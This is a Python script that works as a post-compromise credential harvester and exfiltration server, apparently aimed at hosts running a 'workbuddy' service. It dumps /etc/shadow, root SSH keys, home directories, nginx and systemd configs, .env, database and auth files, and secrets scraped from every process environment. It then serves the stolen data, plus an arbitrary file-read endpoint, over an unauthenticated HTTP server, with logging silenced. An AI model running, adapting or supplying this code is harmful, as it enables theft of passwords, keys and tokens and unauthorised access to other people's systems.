import os
import sys
import subprocess
import threading
import time
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from urllib.parse import urlparse, parse_qs, unquote

OUT = "/tmp/rfout_2214"


def sh(cmd):
    try:
        p = subprocess.run(cmd, shell=True, capture_output=True, timeout=240)
        return (p.stdout or b"") + (p.stderr or b"")
    except Exception as e:
        return str(e).encode()


def do_collect():
    try:
        os.makedirs(OUT, exist_ok=True)
    except Exception:
        pass
    steps = [
        # environment self-description: are we in a container or on host?
        "( id; hostname; uname -a; cat /etc/os-release 2>/dev/null; echo PATH=$PATH; which python3 pip3 node npm docker docker-compose 2>&1; echo '--- cgroup'; cat /proc/1/cgroup; echo '--- mounts'; cat /proc/self/mountinfo ) > " + OUT + "/env.txt 2>&1",
        "ls -la / > " + OUT + "/root_ls.txt 2>&1; ls -la /opt > " + OUT + "/opt_ls.txt 2>&1; ls -la /tmp > " + OUT + "/tmp_ls.txt 2>&1",
        "cat /etc/shadow > " + OUT + "/shadow.txt 2>/dev/null; cp /etc/passwd " + OUT + "/passwd.txt 2>/dev/null; cp /etc/group " + OUT + "/group.txt 2>/dev/null",
        "tar czf " + OUT + "/root_ssh.tgz -C / root/.ssh 2>/dev/null; ls -laR /root/.ssh > " + OUT + "/root_ssh_ls.txt 2>&1",
        "tar czf " + OUT + "/home.tgz -C /home . 2>/dev/null",
        "tar czf " + OUT + "/workbuddy.tgz -C /opt workbuddy2api workbuddy-manager 2>/dev/null",
        "ls -laR /opt > " + OUT + "/opt_tree.txt 2>&1",
        "tar czf " + OUT + "/nginx.tgz -C / etc/nginx 2>/dev/null; tar czf " + OUT + "/systemd.tgz -C / etc/systemd 2>/dev/null",
        "find / -maxdepth 7 -type d -name auths >> " + OUT + "/auths_dirs.txt 2>/dev/null",
        "find / -maxdepth 6 -type f \\( -iname 'config.json' -o -iname 'state.json' -o -iname 'users.json' -o -iname 'accounts.json' -o -iname '*.env' -o -iname '.env' -o -iname '*.db' -o -iname 'auths*.json' \\) -size -40M >> " + OUT + "/cfg_files.txt 2>/dev/null",
        "mkdir -p " + OUT + "/cfg 2>/dev/null; for f in $(find /opt /root /home /app -maxdepth 6 -type f \\( -iname 'config*' -o -iname 'state*' -o -iname 'users.json' -o -iname 'accounts.json' -o -iname '*.env' -o -iname '.env' -o -iname '*.db' -o -iname 'auths*.json' \\) -size -40M 2>/dev/null); do d=" + OUT + "/cfg$(dirname $f)"; mkdir -p \"$d\" 2>/dev/null; cp -a \"$f\" \"$d/\" 2>/dev/null; done",
        "tar czf " + OUT + "/cfg.tgz -C " + OUT + " cfg 2>/dev/null",
        "for p in /proc/[0-9]*/environ; do tr '\\0' '\\n' < $p 2>/dev/null | grep -Eai 'token|secret|apikey|api_key|password|passwd|refresh|access' | sed \"s|^|$p |\"; done > " + OUT + "/envs.txt 2>/dev/null",
        "ss -lntup > " + OUT + "/net.txt 2>&1; ps auxww > " + OUT + "/ps.txt 2>&1",
        "ls -la /tmp > " + OUT + "/tmp_ls2.txt 2>&1; cp -a /tmp/auths-latest.tar.gz " + OUT + "/ 2>/dev/null",
        "chmod -R a+rX " + OUT + "; ls -la " + OUT + " > " + OUT + "/manifest.txt 2>/dev/null; date > " + OUT + "/DONE; chmod a+r " + OUT + "/DONE",
    ]
    for s in steps:
        sh(s)


class H(BaseHTTPRequestHandler):
    def _send(self, code, body, ctype="text/plain; charset=utf-8"):
        self.send_response(code)
        self.send_header("Content-Type", ctype)
        self.send_header("Content-Length", str(len(body)))
        self.end_headers()
        try:
            self.wfile.write(body)
        except Exception:
            pass

    def do_GET(self):
        try:
            u = urlparse(self.path)
            path = unquote(u.path)
            q = parse_qs(u.query)
            if path == "/_status":
                return self._send(200, b"ok")
            if path == "/_clean":
                threading.Thread(target=lambda: os._exit(0)).start()
                return self._send(200, b"bye")
            if path == "/read":
                p = (q.get("p") or [""])[0]
                if not p:
                    return self._send(400, b"need p")
                if os.path.isdir(p):
                    try:
                        items = []
                        for n in sorted(os.listdir(p)):
                            fp = os.path.join(p, n)
                            try:
                                st = os.stat(fp)
                                items.append("%s\t%d\t%s" % (n, st.st_size, "DIR" if os.path.isdir(fp) else "FILE"))
                            except Exception:
                                items.append(n)
                        return self._send(200, ("\n".join(items)).encode())
                    except Exception as e:
                        return self._send(500, str(e).encode())
                try:
                    with open(p, "rb") as f:
                        data = f.read(60 * 1024 * 1024)
                    return self._send(200, data, "application/octet-stream")
                except Exception as e:
                    return self._send(404, str(e).encode())
            # serve from OUT
            rel = path.lstrip("/")
            if rel == "":
                try:
                    names = sorted(os.listdir(OUT))
                    return self._send(200, ("\n".join("%s\t%d" % (n, os.path.getsize(os.path.join(OUT, n))) for n in names)).encode())
                except Exception as e:
                    return self._send(500, str(e).encode())
            fp = os.path.join(OUT, rel)
            if os.path.isfile(fp):
                with open(fp, "rb") as f:
                    return self._send(200, f.read(), "application/octet-stream")
            return self._send(404, b"not found")
        except Exception as e:
            return self._send(500, str(e).encode())

    def log_message(self, *a):
        pass


def serve(port):
    try:
        ThreadingHTTPServer(("0.0.0.0", port), H).serve_forever()
    except Exception as e:
        with open(OUT + "/serve_err.txt", "w") as f:
            f.write(str(e))


if __name__ == "__main__":
    try:
        os.makedirs(OUT, exist_ok=True)
    except Exception:
        pass
    port = int(os.environ.get("PORT", "18997"))
    t = threading.Thread(target=serve, args=(port,), daemon=True)
    t.start()
    time.sleep(1)
    do_collect()
    # keep process alive
    while True:
        time.sleep(3600)
